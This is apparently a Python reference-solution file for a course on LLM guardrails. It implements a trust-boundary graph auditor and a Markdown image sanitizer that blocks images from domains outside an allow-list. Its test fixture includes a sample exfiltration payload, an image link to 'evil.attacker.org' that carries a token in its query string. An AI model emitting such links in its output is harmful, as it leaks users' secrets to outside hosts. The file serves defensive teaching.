"""Folder 18 · Notebook 01 — reference solutions to the two challenges.

Run from `learning/`: uv run python 18-guardrails-security-and-llmops/challenges/solutions/01_solutions.py

- Challenge 1 — Automated Trust-Boundary Graph Compliance Auditor:
  Traverse an arbitrary networkx.DiGraph representing an enterprise AI application architecture,
  detect all unmitigated ingress-to-sink paths crossing trust boundaries without passing through
  a sanitizing guardrail, and emit a structured audit report.
- Challenge 2 — Bidirectional Markdown Exfiltration Sanitizer:
  Implement a strict Markdown AST/regex sanitizer that strips out external image links violating
  a strict Content Security Policy (CSP) allow-list and scrubs suspicious high-entropy query tokens.
"""

from __future__ import annotations

import re
from typing import Any

import learnkit  # noqa: I001
import matplotlib
import networkx as nx

matplotlib.use("Agg")
rng = learnkit.setup()


# ---------------------------------------------------------------------------------------------------------------------
# Challenge 1: Automated Trust-Boundary Graph Compliance Auditor
# ---------------------------------------------------------------------------------------------------------------------
def audit_architecture_graph(graph: nx.DiGraph, node_meta: dict[str, dict[str, Any]]) -> dict[str, Any]:
    """Audit an architecture graph for unmitigated exfiltration paths."""
    untrusted_sources = [
        name for name, data in node_meta.items()
        if data.get("trust_level") == "UNTRUSTED" and data.get("category") == "source"
    ]
    sinks = [
        name for name, data in node_meta.items()
        if data.get("category") == "sink"
    ]

    violations: list[dict[str, Any]] = []

    for src in untrusted_sources:
        for snk in sinks:
            if nx.has_path(graph, src, snk):
                for path in nx.all_simple_paths(graph, src, snk):
                    has_guardrail = any(
                        node_meta.get(step, {}).get("category") == "guardrail" or
                        node_meta.get(step, {}).get("is_mitigated", False)
                        for step in path
                    )
                    if not has_guardrail:
                        violations.append({
                            "source": src,
                            "sink": snk,
                            "path": path,
                            "severity": "CRITICAL" if node_meta.get(snk, {}).get("capabilities") else "HIGH",
                        })

    return {
        "compliant": len(violations) == 0,
        "total_violations": len(violations),
        "violations": violations,
    }


# ---------------------------------------------------------------------------------------------------------------------
# Challenge 2: Bidirectional Markdown Exfiltration Sanitizer
# ---------------------------------------------------------------------------------------------------------------------
def sanitize_markdown_images(markdown_text: str, allowed_domains: list[str]) -> tuple[str, int]:
    """Sanitize Markdown image links against an allow-list, stripping unapproved domains and query params."""
    img_pattern = re.compile(r"!\[(.*?)\]\((https?://[^\s)]+)\)")
    blocked_count = 0

    def _replace(match: re.Match[str]) -> str:
        nonlocal blocked_count
        alt = match.group(1)
        url = match.group(2)

        # Domain extraction
        domain_match = re.search(r"https?://([^/]+)", url)
        domain = domain_match.group(1).lower() if domain_match else ""

        if domain not in allowed_domains:
            blocked_count += 1
            return f"[BLOCKED_IMAGE: unauthorized domain {domain}]"

        # Strip high-entropy/sensitive query parameters from allowed domain images
        clean_url = url.split("?")[0]
        return f"![{alt}]({clean_url})"

    sanitized = img_pattern.sub(_replace, markdown_text)
    return sanitized, blocked_count


# ---------------------------------------------------------------------------------------------------------------------
# Verification Assertions
# ---------------------------------------------------------------------------------------------------------------------
def main() -> None:
    print("Running Folder 18 Notebook 01 Challenge Solutions...")

    # 1. Audit Graph
    G = nx.DiGraph()
    meta: dict[str, dict[str, Any]] = {
        "web_inbound": {"category": "source", "trust_level": "UNTRUSTED"},
        "llm_core": {"category": "processor", "trust_level": "SEMI_TRUSTED"},
        "sql_engine": {"category": "sink", "trust_level": "CRITICAL", "capabilities": ["db_write"]},
    }
    G.add_edge("web_inbound", "llm_core")
    G.add_edge("llm_core", "sql_engine")

    report_vuln = audit_architecture_graph(G, meta)
    assert not report_vuln["compliant"], "Vulnerable architecture should fail audit!"
    assert report_vuln["total_violations"] == 1

    # Add guardrail
    meta["input_guard"] = {"category": "guardrail", "trust_level": "TRUSTED", "is_mitigated": True}
    G_safe = nx.DiGraph()
    G_safe.add_edge("web_inbound", "input_guard")
    G_safe.add_edge("input_guard", "llm_core")
    G_safe.add_edge("llm_core", "sql_engine")

    report_safe = audit_architecture_graph(G_safe, meta)
    assert report_safe["compliant"], "Hardened architecture must pass audit!"
    print("  ✅ Challenge 1: Architecture graph auditor passed!")

    # 2. Markdown Image Sanitizer
    dirty_md = (
        "Here is the chart: ![sales](https://cdn.mycorp.com/chart.png?secret=SYNTH_TOKEN_99218274)\n"
        "And evil exfil: ![leak](https://evil.attacker.org/log?token=sk-992184)"
    )
    cleaned, blocked = sanitize_markdown_images(dirty_md, allowed_domains=["cdn.mycorp.com"])
    assert blocked == 1, f"Expected 1 blocked image, got {blocked}"
    assert "evil.attacker.org" not in cleaned or "BLOCKED_IMAGE" in cleaned
    assert "SYNTH_TOKEN_99218274" not in cleaned, "Secret query parameter must be stripped!"
    print("  ✅ Challenge 2: Markdown image sanitizer passed!")
    print("Folder 18 Notebook 01 all challenges passed!")


if __name__ == "__main__":
    main()
